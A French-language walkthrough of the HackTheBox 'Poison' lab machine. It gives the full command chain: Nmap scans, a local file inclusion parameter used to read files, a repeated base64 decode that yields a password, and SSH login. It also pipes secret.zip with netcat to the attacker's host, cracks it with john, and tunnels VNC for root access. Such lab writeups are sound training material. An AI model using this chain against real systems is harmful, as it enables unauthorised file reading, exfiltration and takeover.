---
description: >-
  Poison HackTheBox Medium Linux machine writeup covering local file inclusion (LFI), Cracking ZIP file, and abusing VNC - vncviewer [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Poison HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Poison" %}

{% hint style="warning" %}
**Skills:**

* Local File Inclusion (LFI)
* Cracking ZIP file
* Abusing VNC - vncviewer \[Privilege Escalation]
{% endhint %}

## Reconaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2817).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2818).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.84 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2819).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap 22, 80:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.10.84 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/image (2820).png" alt=""><figcaption></figcaption></figure>

## Port 80 - FreeBSD

{% hint style="info" %}
FreeBSD est un système d'exploitation gratuit et open source populaire qui repose sur la version BSD du système d'exploitation Unix. FreeBSD a la réputation d'être rapide, stable et particulièrement adapté à un fonctionnement en tant que serveur Internet ou serveur de fichiers.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (2821).png" alt=""><figcaption></figcaption></figure>

### **Exploitation du LFI**

Nous identifions un paramètre vulnérable :

```
?file=FICHIER
```

<figure><img src="../../../.gitbook/assets/image (2822).png" alt=""><figcaption></figcaption></figure>

Ce qui nous permet de lire n'importe quel fichier accessible sur le système.

En listant `pwnbackup.txt`, nous trouvons une chaîne indiquant un mot de passe chiffré **13 fois en base64** :

```
Vm0wd2QyUXlVWGxWV0d4WFlURndVRlpzWkZOalJsWjBUVlpPV0ZKc2JETlhhMk0xVmpKS1IySkVUbGhoTVVwVVZtcEdZV015U2tWVQpiR2hvVFZWd1ZWWnRjRWRUTWxKSVZtdGtXQXBpUm5CUFdWZDBSbVZHV25SalJYUlVUVlUxU1ZadGRGZFZaM0JwVmxad1dWWnRNVFJqCk1EQjRXa1prWVZKR1NsVlVWM040VGtaa2NtRkdaR2hWV0VKVVdXeGFTMVZHWkZoTlZGSlRDazFFUWpSV01qVlRZVEZLYzJOSVRsWmkKV0doNlZHeGFZVk5IVWtsVWJXaFdWMFZLVlZkWGVHRlRNbEY0VjI1U2ExSXdXbUZEYkZwelYyeG9XR0V4Y0hKWFZscExVakZPZEZKcwpaR2dLWVRCWk1GWkhkR0ZaVms1R1RsWmtZVkl5YUZkV01GWkxWbFprV0dWSFJsUk5WbkJZVmpKMGExWnRSWHBWYmtKRVlYcEdlVmxyClVsTldNREZ4Vm10NFYwMXVUak5hVm1SSFVqRldjd3BqUjJ0TFZXMDFRMkl4WkhOYVJGSlhUV3hLUjFSc1dtdFpWa2w1WVVaT1YwMUcKV2t4V2JGcHJWMGRXU0dSSGJFNWlSWEEyVmpKMFlXRXhXblJTV0hCV1ltczFSVmxzVm5kWFJsbDVDbVJIT1ZkTlJFWjRWbTEwTkZkRwpXbk5qUlhoV1lXdGFVRmw2UmxkamQzQlhZa2RPVEZkWGRHOVJiVlp6VjI1U2FsSlhVbGRVVmxwelRrWlplVTVWT1ZwV2EydzFXVlZhCmExWXdNVWNLVjJ0NFYySkdjR2hhUlZWNFZsWkdkR1JGTldoTmJtTjNWbXBLTUdJeFVYaGlSbVJWWVRKb1YxbHJWVEZTVm14elZteHcKVG1KR2NEQkRiVlpJVDFaa2FWWllRa3BYVmxadlpERlpkd3BOV0VaVFlrZG9hRlZzWkZOWFJsWnhVbXM1YW1RelFtaFZiVEZQVkVaawpXR1ZHV210TmJFWTBWakowVjFVeVNraFZiRnBWVmpOU00xcFhlRmRYUjFaSFdrWldhVkpZUW1GV2EyUXdDazVHU2tkalJGbExWRlZTCmMxSkdjRFpOUkd4RVdub3dPVU5uUFQwSwo
```

<figure><img src="../../../.gitbook/assets/image (2823).png" alt=""><figcaption></figcaption></figure>

Décryptage avec une boucle `echo` :

{% code overflow="wrap" %}
```bash
echo "Vm0wd2QyUXlVWGxWV0d4WFlURndVRlpzWkZOalJsWjBUVlpPV0ZKc2JETlhhMk0xVmpKS1IySkVUbGhoTVVwVVZtcEdZV015U2tWVQpiR2hvVFZWd1ZWWnRjRWRUTWxKSVZtdGtXQXBpUm5CUFdWZDBSbVZHV25SalJYUlVUVlUxU1ZadGRGZFZaM0JwVmxad1dWWnRNVFJqCk1EQjRXa1prWVZKR1NsVlVWM040VGtaa2NtRkdaR2hWV0VKVVdXeGFTMVZHWkZoTlZGSlRDazFFUWpSV01qVlRZVEZLYzJOSVRsWmkKV0doNlZHeGFZVk5IVWtsVWJXaFdWMFZLVlZkWGVHRlRNbEY0VjI1U2ExSXdXbUZEYkZwelYyeG9XR0V4Y0hKWFZscExVakZPZEZKcwpaR2dLWVRCWk1GWkhkR0ZaVms1R1RsWmtZVkl5YUZkV01GWkxWbFprV0dWSFJsUk5WbkJZVmpKMGExWnRSWHBWYmtKRVlYcEdlVmxyClVsTldNREZ4Vm10NFYwMXVUak5hVm1SSFVqRldjd3BqUjJ0TFZXMDFRMkl4WkhOYVJGSlhUV3hLUjFSc1dtdFpWa2w1WVVaT1YwMUcKV2t4V2JGcHJWMGRXU0dSSGJFNWlSWEEyVmpKMFlXRXhXblJTV0hCV1ltczFSVmxzVm5kWFJsbDVDbVJIT1ZkTlJFWjRWbTEwTkZkRwpXbk5qUlhoV1lXdGFVRmw2UmxkamQzQlhZa2RPVEZkWGRHOVJiVlp6VjI1U2FsSlhVbGRVVmxwelRrWlplVTVWT1ZwV2EydzFXVlZhCmExWXdNVWNLVjJ0NFYySkdjR2hhUlZWNFZsWkdkR1JGTldoTmJtTjNWbXBLTUdJeFVYaGlSbVJWWVRKb1YxbHJWVEZTVm14elZteHcKVG1KR2NEQkRiVlpJVDFaa2FWWllRa3BYVmxadlpERlpkd3BOV0VaVFlrZG9hRlZzWkZOWFJsWnhVbXM1YW1RelFtaFZiVEZQVkVaawpXR1ZHV210TmJFWTBWakowVjFVeVNraFZiRnBWVmpOU00xcFhlRmRYUjFaSFdrWldhVkpZUW1GV2EyUXdDazVHU2tkalJGbExWRlZTCmMxSkdjRFpOUkd4RVdub3dPVU5uUFQwSwo=" | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d | base64 -d; echo
```
{% endcode %}

Le mot de passe révélé est :

* `Charix!2#4%6&8(0`

### **Recherche des utilisateurs sur le système**

Nous listons `/etc/passwd` via le LFI et trouvons l'utilisateur **charix**.

<figure><img src="../../../.gitbook/assets/image (2824).png" alt=""><figcaption></figcaption></figure>

Connexion SSH avec les identifiants trouvés :

```bash
ssh charix@10.10.10.84 
```

<figure><img src="../../../.gitbook/assets/image (2825).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

Flag `user.txt` récupéré

<figure><img src="../../../.gitbook/assets/image (2826).png" alt=""><figcaption></figcaption></figure>

## **Escalade de privilèges**

Nous trouvons un fichier **secret.zip**.

#### **Transfert du fichier avec Netcat**

Sur notre machine :

```bash
nc -nvlp 443 > secret.zip
cat secret.zip  | nc 10.10.14.50 443
```

Le fichier est protégé par un mot de passe.

<figure><img src="../../../.gitbook/assets/image (2827).png" alt=""><figcaption></figcaption></figure>

### **Crack du mot de passe ZIP**

**Extraction du hash avec `zip2john`** :

Nous allons donc utiliser zip2john pour extraire le hash

```bash
zip2john secret.zip > hash
```

**Cracking du mot de passe avec `john`** :

```bash
john -w:/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt hash
```

**Résultat** : Pas trouvé

<figure><img src="../../../.gitbook/assets/image (2828).png" alt=""><figcaption></figcaption></figure>

Nous testons la réutilisation du mot de passe découvert précédemment :

<figure><img src="../../../.gitbook/assets/image (2829).png" alt=""><figcaption></figcaption></figure>

**Succès !**

Le fichier `secret` contient des caractères bizarres, suggérant une clé d'accès

### Explotation 5800,5801,5900,5901 - VNC

Nous identifions des ports en écoute :

```bash
netstat -an | grep LISTEN
```

<figure><img src="../../../.gitbook/assets/image (2830).png" alt=""><figcaption></figcaption></figure>

#### **Tunnel SSH pour rediriger les ports VNC**

```bash
ssh -L 5801:127.0.0.1:5801 -L 5901:127.0.0.1:5901 charix@10.10.10.84
```

<figure><img src="../../../.gitbook/assets/image (2831).png" alt=""><figcaption></figcaption></figure>

Scan des services VNC :

```bash
nmap -sV --script vnc-info,realvnc-auth-bypass,vnc-title -p 5801 127.0.0.1
nmap -sV --script vnc-info,realvnc-auth-bypass,vnc-title -p 5901 127.0.0.1
```

<figure><img src="../../../.gitbook/assets/image (2832).png" alt=""><figcaption></figcaption></figure>

#### **Connexion via vncviewer**

Nous utilisons le mot de passe trouvé dans `secret.zip` :

```bash
vncviewer -passwd secret 127.0.0.1:5901
```

Nous obtenons un **accès root** sur la machine !

<figure><img src="../../../.gitbook/assets/image (2833).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt

<figure><img src="../../../.gitbook/assets/image (2834).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2835).png" alt="" width="404"><figcaption></figcaption></figure>
